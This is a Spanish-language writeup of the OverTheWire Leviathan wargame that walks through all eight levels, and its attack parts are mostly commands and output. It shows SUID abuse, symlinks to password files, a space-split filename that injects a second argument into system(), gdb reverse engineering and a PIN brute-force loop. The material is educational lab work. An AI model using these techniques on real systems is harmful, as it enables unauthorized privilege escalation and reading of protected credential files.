---
title: "OverTheWire: Leviathan (Completo)"
categories: [Ciberseguridad, Wargames]
tags: [OverTheWire, Leviathan, Linux, Writeup, Ingeniería Inversa, gdb]
date: 2026-12-22
published: true
page_id: 32
---

{% assign _001_shell = site.posts | where: "page_id", 1 | first %}
{% assign _026_enum_ofensiva = site.posts | where: "page_id", 26 | first %}
{% assign _028_escalada_privilegios = site.posts | where: "page_id", 28 | first %}

## Introducción a Leviathan

**Leviathan** es un wargame clásico de **<a href="https://overthewire.org/wargames/" target="_blank" rel="noopener noreferrer">OverTheWire</a>** ideal para dar el salto desde los comandos básicos de terminal hacia el **análisis de binarios en Linux**, el abuso de permisos **SUID** y la manipulación de rutas y entradas. No exige conocimientos previos de programación, pero te obliga a pensar como analista: observar qué hace un programa antes de ejecutarlo a ciegas.

En este *writeup* cubrimos los 8 niveles (`leviathan0` a `leviathan7`) combinando el **análisis dinámico** (`ltrace`) con **ingeniería inversa** (`gdb`) donde realmente aporta valor frente a la fuerza bruta.

> **Nota sobre spoilers:** Conforme a la petición oficial del servidor en el nivel final, las contraseñas reales han sido censuradas (`********`) para preservar el reto y enfocar la guía en la metodología técnica.

## Ficha técnica y herramientas

| Atributo | Detalle |
| :--- | :--- |
| **Plataforma** | Linux / x86 (ELF 32-bit) |
| **Dificultad** | 1 / 10 |
| **Niveles** | 8 (`leviathan0` a `leviathan7`) |
| **Servidor SSH** | `leviathan.labs.overthewire.org` (Puerto `2223`) |
| **Acceso inicial** | Usuario: `leviathan0` / Contraseña: `leviathan0` |
| **Ruta de contraseñas** | `/etc/leviathan_pass/leviathanX` |
| **Nota de laboratorio** | Evitar dejar archivos temporales en `~`; usar `/tmp` o `mktemp -d` cuando haga falta |

* **Análisis dinámico:** `ltrace`, `gdb`.

* **Reconocimiento y utilidades:** `ls`, `file`, `grep`, `ln`, `python3`.

* **Conceptos clave:** binarios SUID (vistos en nuestra entrada de <a href="{{ _028_escalada_privilegios.url }}">escalada de privilegios</a>), enlaces simbólicos, comparación de cadenas, inyección de argumentos en `system()` e ingeniería inversa básica.

## Índice

* [Nivel 0 → 1](#nivel-0) — Reconocimiento de archivos ocultos y `grep`
* [Nivel 1 → 2](#nivel-1) — Análisis dinámico con `ltrace` (`strcmp`)
* [Nivel 2 → 3](#nivel-2) — Inyección de comandos en `printfile` (`access` / `system`)
* [Nivel 3 → 4](#nivel-3) — Comparación de entrada en `level3` (`ltrace`)
* [Nivel 4 → 5](#nivel-4) — Decodificación binaria a ASCII
* [Nivel 5 → 6](#nivel-5) — Abuso de enlace simbólico en `/tmp/file.log`
* [Nivel 6 → 7](#nivel-6) — Ingeniería inversa con `gdb` y fuerza bruta
  * [Método A: Ingeniería inversa con `gdb`](#nivel-6-gdb)
  * [Método B: Fuerza bruta (`0000`–`9999`)](#nivel-6-bruteforce)
* [Nivel 7](#nivel-7) — Cierre del Wargame

<div id="nivel-0"></div>
## Nivel 0 → 1: Archivos ocultos y filtrado con `grep`

### 1. Reconocimiento

Nos conectamos por SSH como `leviathan0` y aplicamos una enumeración básica del directorio *home*:

```bash
# Comando: conexión inicial por SSH
$ ssh leviathan0@leviathan.labs.overthewire.org -p 2223
```

```bash
# Comando: listar archivos incluyendo ocultos
$ ls -la
total 24
drwxr-xr-x   3 root       root       4096 Oct 25 13:39 .
drwxr-xr-x 150 root       root       4096 Oct 25 13:40 ..
drwxr-x---   2 leviathan1 leviathan0 4096 Oct 25 13:39 .backup
-rw-r--r--   1 root       root        220 Feb 13  2026 .bash_logout
-rw-r--r--   1 root       root       3851 Oct 25 13:21 .bashrc
-rw-r--r--   1 root       root        807 Feb 13  2026 .profile
```

Dentro de `.backup/` encontramos `bookmarks.html`, un archivo de ~133 KB (`133259` bytes) con abundante contenido HTML:

```bash
# Comando: inspeccionar contenido de .backup/
$ ls -la .backup/
total 140
drwxr-x--- 2 leviathan1 leviathan0   4096 Oct 25 13:39 .
drwxr-xr-x 3 root       root         4096 Oct 25 13:39 ..
-rw-r----- 1 leviathan1 leviathan0 133259 Oct 25 13:39 bookmarks.html
```

### 2. Análisis y explotación

Filtramos el archivo con `grep` buscando `password` o `leviathan` sin distinguir mayúsculas (`-i`) y usando expresiones regulares extendidas (`-E`):

```bash
# Comando: filtrar líneas relevantes en bookmarks.html
$ grep -iE "password|leviathan" .backup/bookmarks.html
<DT><A HREF="http://leviathan.labs.overthewire.org/passwordus.html | 
This will be fixed later, the password for leviathan1 is ********" 
ADD_DATE="1155384634" LAST_CHARSET="ISO-8859-1" ID="rdf:#$2wIU71">
password to leviathan1</A>
```

### 3. Acceso al siguiente nivel

* **Contraseña `leviathan1`:** `********`

* **Conexión:** `ssh leviathan1@leviathan.labs.overthewire.org -p 2223`

<div id="nivel-1"></div>
## Nivel 1 → 2: Análisis de `strcmp()` y SUID

### 1. Reconocimiento

Al iniciar sesión como `leviathan1`, encontramos el binario `check` con el bit **SUID** (`-r-sr-x---`) y propietario `leviathan2`. Con `file` confirmamos que es un ejecutable ELF de 32 bits enlazado dinámicamente:

```bash
# Comando: listar el directorio y verificar tipo de binario
$ ls -la
-r-sr-x---   1 leviathan2 leviathan1 15080 Oct 25 13:39 check
$ file check
check: setuid ELF 32-bit LSB executable, Intel i386, version 1 (SYSV), 
dynamically linked, interpreter /lib/ld-linux.so.2, 
BuildID[sha1]=f6b58bfe47f164d0908615cb96f39ed36ce1431d, 
for GNU/Linux 3.2.0, not stripped
```

### 2. Análisis

Trazamos las llamadas a funciones de biblioteca con `ltrace` para inspeccionar su comportamiento en tiempo de ejecución:

```bash
# Comando: trazar llamadas a librerías con ltrace
$ ltrace ./check
printf("password: ")                                         = 10
getchar(0xf7fc5320, 0xf7fc3000, 0x786573, 0x646f67password: 1234
)          = 49
getchar(0xf7fc5320, 0xf7fc3031, 0x786573, 0x646f67)          = 50
getchar(0xf7fc5320, 0xf7fc3231, 0x786573, 0x646f67)          = 51
strcmp("123", "sex")                                         = -1
puts("Wrong password, Good Bye ..."Wrong password, Good Bye ...
)                         = 29
+++ exited (status 0) +++
```

El binario lee los primeros 3 caracteres con `getchar()` y los compara con `"sex"` mediante `strcmp()`. El comportamiento observado depende de la entrada y de la implementación concreta del reto.

### 3. Explotación

Ejecutamos `./check` directamente (sin `ltrace`, ya que `ptrace` ignora el bit SUID) e introducimos `sex` para obtener una <a href="{{ _001_shell.url }}">Shell</a> con privilegios efectivos de `leviathan2`:

```bash
# Comando: ejecutar binario SUID con la clave encontrada
$ ./check
password: sex
$ whoami
leviathan2
$ cat /etc/leviathan_pass/leviathan2
********
```

* **Contraseña `leviathan2`:** `********`

* **Conexión:** `ssh leviathan2@leviathan.labs.overthewire.org -p 2223`

<div id="nivel-2"></div>
## Nivel 2 → 3: Inyección de argumentos mediante `system()`

### 1. Reconocimiento

Al iniciar sesión como `leviathan2`, encontramos el binario SUID `printfile` propiedad de `leviathan3`. Al intentar leer `/etc/leviathan_pass/leviathan3` directamente, el programa rechaza el acceso:

```bash
# Comando: inspeccionar permisos y probar ejecución directa
$ ls -la
-r-sr-x---   1 leviathan3 leviathan2 15068 Oct 25 13:39 printfile
$ file printfile
printfile: setuid ELF 32-bit LSB executable, Intel i386, version 1 (SYSV), 
dynamically linked, interpreter /lib/ld-linux.so.2, 
BuildID[sha1]=edf95678ff2bfd80bf9c289f61a91a378c55cfb8, 
for GNU/Linux 3.2.0, not stripped
$ ./printfile /etc/leviathan_pass/leviathan3
You cant have that file...
```

### 2. Análisis

Creamos un directorio temporal de trabajo y trazamos el comportamiento de `printfile` sobre un archivo propio (`levi`) usando `ltrace`:

```bash
# Comando: crear entorno temporal y trazar printfile
$ mktemp -d
/tmp/tmp.k7lnmd79GI
$ chmod 777 /tmp/tmp.k7lnmd79GI
$ cd /tmp/tmp.k7lnmd79GI
$ echo "Nice!" > levi
$ ltrace ~/printfile levi
access("levi", 4)                                            = 0
snprintf("/bin/cat levi", 511, "/bin/cat %s", "levi")        = 13
geteuid()                                                    = 12002
geteuid()                                                    = 12002
setreuid(12002, 12002)                                       = 0
system("/bin/cat levi"Nice!
 <no return ...>
--- SIGCHLD (Child exited) ---
<... system resumed> )                                       = 0
+++ exited (status 0) +++
```

Aquí aparecen dos fallos encadenables:

* `access("...", R_OK)` verifica los permisos usando el **UID real** (`leviathan2`), mientras que la lectura ocurre después con privilegios elevados (`leviathan3`).

* `snprintf("/bin/cat %s", argv[1])` construye el comando para `system()` sin entrecomillar ni escapar espacios en el nombre del archivo.

### 3. Explotación

Tenemos un archivo de texto llamado `levi` y ahora crearemos un enlace simbólico llamado `file` apuntando a `/etc/leviathan_pass/leviathan3` y finalmente creamos un tercer archivo con el nombre de ambos separados por un espacio: `"file levi"`. Desde el binario `access()` aprueba el archivo `"file levi"` porque es nuestro, pero `system("/bin/cat file levi")` divide la cadena en dos nombres de archivo. La shell interpreta `file` como el enlace simbólico al archivo protegido y `levi` como el archivo de texto propio:

```bash
# Comando: crear enlace simbólico y archivo con espacio
$ ln -s /etc/leviathan_pass/leviathan3 file
$ touch "file levi"
$ ~/printfile "file levi"
********
Nice!
```

* **Contraseña `leviathan3`:** `********`

* **Conexión:** `ssh leviathan3@leviathan.labs.overthewire.org -p 2223`

<div id="nivel-3"></div>
## Nivel 3 → 4: Comparación de cadenas en `level3`

### 1. Reconocimiento y análisis

En `leviathan3` encontramos el binario SUID `level3` (con información de depuración, *with debug_info, not stripped*). Trazamos su ejecución con `ltrace`:

```bash
# Comando: listar binario y trazar con ltrace
$ ls -la
-r-sr-x---   1 leviathan4 leviathan3 18164 Oct 25 13:39 level3
$ ltrace ./level3
strcmp("h0no33", "kakaka")                                   = -1
printf("Enter the password> ")                               = 20
fgets(Enter the password> 1234
"1234\n", 256, 0xf7fa35a0)                             = 0xffffd17c
strcmp("1234\n", "snlprintf\n")                              = -1
puts("bzzzzzzzzap. WRONG"bzzzzzzzzap. WRONG
)                                   = 19
+++ exited (status 0) +++
```

El programa captura la entrada con `fgets()` y la compara con `"snlprintf\n"` mediante `strcmp()`.

### 2. Explotación

```bash
# Comando: ejecutar binario SUID con la clave encontrada
$ ./level3
Enter the password> snlprintf
[You've got shell]!
$ whoami
leviathan4
$ cat /etc/leviathan_pass/leviathan4
********
```

* **Contraseña `leviathan4`:** `********`

* **Conexión:** `ssh leviathan4@leviathan.labs.overthewire.org -p 2223`

<div id="nivel-4"></div>
## Nivel 4 → 5: Directorios ocultos y decodificación binaria

### 1. Reconocimiento

En `leviathan4` encontramos el directorio oculto `.trash` y dentro el binario SUID `bin`, propiedad de `leviathan5`:

```bash
# Comando: localizar .trash y revisar su contenido
$ ls -la
dr-xr-x---   2 root leviathan4 4096 Oct 25 13:39 .trash
$ ls -la .trash/
-r-sr-x--- 1 leviathan5 leviathan4 14936 Oct 25 13:39 bin
```

### 2. Análisis y explotación

Al ejecutar `.trash/bin`, imprime una cadena en binario (8 bits por carácter). La decodificamos por tubería a ASCII con Python en una sola línea:

```bash
# Comando: ejecutar binario y decodificar salida binaria a ASCII
$ cd .trash/
$ ./bin
01000010 01110101 01100010 00111001 01100111 01011010 00110011 01000010 01000111 01010101 00001010
$ ./bin | python3 -c 'import sys; print("".join(chr(int(b, 2)) for b in sys.stdin.read().split()), end="")'
********
```

* **Contraseña `leviathan5`:** `********`

* **Conexión:** `ssh leviathan5@leviathan.labs.overthewire.org -p 2223`

<div id="nivel-5"></div>
## Nivel 5 → 6: Abuso de rutas temporales con enlaces simbólicos

### 1. Reconocimiento y análisis

En `leviathan5` encontramos el binario SUID `leviathan5`, propiedad de `leviathan6`. Al trazarlo con `ltrace`, observamos que intenta abrir `/tmp/file.log`:

```bash
# Comando: trazar apertura de archivo en leviathan5
$ ltrace ~/leviathan5
fopen("/tmp/file.log", "r")                                  = nil
puts("Cannot find /tmp/file.log"Cannot find /tmp/file.log
)                            = 26
exit(-1 <no return ...>
+++ exited (status 255) +++
```

### 2. Explotación

Creamos un enlace simbólico en `/tmp/file.log` apuntando a `/etc/leviathan_pass/leviathan6` y ejecutamos `~/leviathan5`:

```bash
# Comando: crear enlace simbólico y ejecutar binario SUID
$ cd /tmp
$ ln -s /etc/leviathan_pass/leviathan6 file.log
$ ~/leviathan5
********
```

* **Contraseña `leviathan6`:** `********`

* **Conexión:** `ssh leviathan6@leviathan.labs.overthewire.org -p 2223`

<div id="nivel-6"></div>
## Nivel 6 → 7: Ingeniería inversa con `gdb` vs. Fuerza bruta

### 1. Reconocimiento

Al iniciar sesión como `leviathan6`, encontramos el binario SUID `leviathan6` (`15032` bytes), que exige un código numérico de 4 dígitos y rechaza entradas inválidas con `Wrong`:

```bash
# Comando: revisar permisos y probar ejecución básica
$ ls -la
-r-sr-x---   1 leviathan7 leviathan6 15032 Oct 25 13:39 leviathan6
$ ./leviathan6
usage: ./leviathan6 <4 digit code>
$ ./leviathan6 0000
Wrong
```

<div id="nivel-6-gdb"></div>
### 2. Método A: Ingeniería inversa y lectura de memoria con `gdb`

Ni `strings` ni `ltrace` revelan el PIN de forma directa (en `ltrace` solo ves `atoi` y `puts("Wrong")`), así que conviene inspeccionar el flujo de `main`. Al desensamblar la función, el tramo crítico muestra dónde se guarda la constante, dónde se compara y qué direcciones cierran el bloque:

```bash
# Comando: abrir el binario en gdb y desensamblar main
$ gdb --args leviathan6 0000
(gdb) disassemble main
   0x080491da <+20>:	movl   $0x1bd3,-0xc(%ebp)
   ...
   0x08049212 <+76>:	call   0x80490a0 <atoi@plt>
   0x0804921a <+84>:	cmp    %eax,-0xc(%ebp)
   0x0804921d <+87>:	jne    0x804924a <main+132>
   0x08049230 <+106>:	call   0x8049090 <setreuid@plt>
   0x08049240 <+122>:	call   0x8049070 <system@plt>
   0x08049248 <+130>:	jmp    0x804925a <main+148>
   0x0804924a <+132>:	sub    $0xc,%esp
   ...
   0x08049252 <+140>:	call   0x8049060 <puts@plt>
   0x08049257 <+145>:	add    $0x10,%esp
   0x0804925a <+148>:	mov    $0x0,%eax
   0x0804925f <+153>:	lea    -0x8(%ebp),%esp
   ...
   0x08049268 <+162>:	ret
```

* **Constante en el *stack* (`<main+20>`):** `movl $0x1bd3,-0xc(%ebp)` coloca el valor objetivo en el marco de pila antes de validar `argc`.

* **Conversión y comparación (`<main+76>` y `<main+84>`):** `atoi@plt` convierte el argumento de texto a entero en `%eax`, y `cmp %eax,-0xc(%ebp)` contrasta el PIN esperado contra tu entrada.

* **Convergencia del flujo (`<main+130>` y `<main+148>`):** tanto la rama de éxito (tras `setreuid@plt` y `system@plt`) como la de fallo (tras `puts("Wrong")`) convergen en `0x0804925a <+148>`, el punto de salida limpia de `main` antes del `ret`.

Colocamos el *breakpoint* en `*0x804925a` para detenernos justo en esa convergencia, calcular la dirección de `-0xc(%ebp)`, leer el `DWORD` en hexadecimal y convertirlo a decimal:

```bash
(gdb) break *0x804925a
(gdb) run
Wrong

Breakpoint 1, 0x0804925a in main ()
(gdb) print $ebp-0xc
$1 = (void *) 0xffffd27c
(gdb) x 0xffffd27c
0xffffd27c:	0x00001bd3
(gdb) print/d 0x00001bd3
$2 = 7123
```

*(Matiz técnico: en una depuración más fina también puedes romper en `*0x804921a` para inspeccionar `%eax` ya convertido por `atoi` justo antes del `cmp`. Usar `*0x804925a` funciona como atajo de inspección post-ejecución porque el marco de `ebp` sigue intacto; las direcciones exactas pueden variar si el binario cambia).*

<div id="nivel-6-bruteforce"></div>
### 3. Método B: Fuerza bruta (`0000`–`9999`) como alternativa

Cuando no tienes símbolos, el binario está ofuscado o la comparación no deja una constante trivial en el desensamblado, el espacio de 4 dígitos (`10 000` combinaciones) sigue siendo abordable con un bucle en Bash:

#### Variante 1: detectar el éxito por bloqueo

```bash
# Comando: fuerza bruta de 0000 a 9999 en Bash
$ for PIN in {0000..9999}; do printf "Probando PIN: %s\r" "$PIN"; ./leviathan6 "$PIN" &>/dev/null; done
```

Esta variante depende de que el PIN correcto abra una shell y deje el proceso en ejecución. El bucle se detiene cuando el programa queda esperando entrada, por lo que el último PIN mostrado suele ser el correcto.

#### Variante 2: detectar el éxito con `timeout`

Una opción más explícita es limitar el tiempo de ejecución de cada prueba y comprobar si `timeout` terminó el proceso:

```bash
# Comando: fuerza bruta con límite de tiempo y detección del PIN
$ for PIN in {0000..9999}; do
    printf "Probando PIN: %s\r" "$PIN"
    timeout 1 ./leviathan6 "$PIN" >/dev/null 2>&1
    status=$?

    if [ "$status" -eq 124 ]; then
        printf '\nPIN encontrado: %s\n' "$PIN"
        break
    fi
done
```

**Cómo funciona:**

* `timeout 1`: permite un segundo de ejecución por cada PIN.
* Los PIN incorrectos terminan antes del límite y el programa devuelve un código distinto de `124`.
* El PIN correcto abre una shell que permanece activa; `timeout` la termina y devuelve `124`.
* `if [ "$status" -eq 124 ]`: reconoce ese bloqueo como el éxito de la prueba.
* `break`: detiene el bucle al encontrar el PIN.

Esta variante es más clara porque muestra el PIN encontrado y no requiere deducir el éxito por la shell bloqueada. Sin embargo, el código `124` depende de que `timeout` esté disponible y de que el binario no termine por sí mismo con ese código.

El contraste entre ambos métodos resume bien el nivel: **la fuerza bruta puede resolver el espacio de 4 dígitos, pero la ingeniería inversa permite identificar la constante y explica por qué el diseño es frágil** (secreto *hardcodeado* en el código de máquina).

### 4. Explotación

```bash
# Comando: ejecutar con el PIN correcto (7123)
$ ./leviathan6 7123
$ whoami
leviathan7
$ cat /etc/leviathan_pass/leviathan7
********
```

* **Contraseña `leviathan7`:** `********`

* **Conexión:** `ssh leviathan7@leviathan.labs.overthewire.org -p 2223`

<div id="nivel-7"></div>
## Nivel 7 → End: Cierre del Wargame

Al conectarnos como `leviathan7`, encontramos el archivo `CONGRATULATIONS` en su directorio *home*:

```bash
# Comando: leer el mensaje final de Leviathan
$ ls -la
-r--r-----   1 leviathan7 leviathan7  178 Oct 25 13:39 CONGRATULATIONS
$ cat CONGRATULATIONS
Well Done, you seem to have used a *nix system before, now try something more serious.
(Please don't post writeups, solutions or spoilers about the games on the web. Thank you!)
```

## Cierre

Con **Leviathan** completado, ya tienes una base práctica en permisos SUID, enlaces simbólicos, `ltrace` y tus primeros pasos en ingeniería inversa con `gdb`.
